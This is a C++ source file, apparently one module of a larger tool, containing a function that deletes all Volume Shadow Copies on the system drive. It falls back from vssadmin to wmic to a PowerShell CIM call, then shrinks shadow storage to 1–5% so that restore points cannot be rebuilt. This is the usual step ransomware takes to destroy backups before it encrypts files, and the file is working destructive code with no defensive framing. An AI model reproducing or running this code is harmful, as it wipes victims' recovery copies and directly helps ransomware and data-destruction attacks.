#include "px.hpp"

namespace px::shadow {

void all(const Config& c, Stats& st) {
    auto d = util::sysdrive();
    if (c.dry_run) {
        log::info(L"[shadow] would delete all shadows on " + d);
        return;
    }
    int rc = sh::run(L"vssadmin delete shadows /for=" + d + L" /all /quiet");
    if (rc != 0) rc = sh::run(L"wmic shadowcopy delete /nointeractive");
    if (rc != 0)
        sh::run(L"powershell -NoProfile -Command \"Get-CimInstance Win32_ShadowCopy | "
                L"ForEach-Object { $_.Delete() }\"");

    if (sh::run(L"vssadmin resize shadowstorage /for=" + d + L" /on=" + d + L" /maxsize=1%") != 0)
        sh::run(L"vssadmin resize shadowstorage /for=" + d + L" /on=" + d + L" /maxsize=5%");

    if (rc == 0) ++st.keys;
    else { ++st.skipped; log::warn(L"[shadow] deletion reported failure"); }
}

} // namespace px::shadow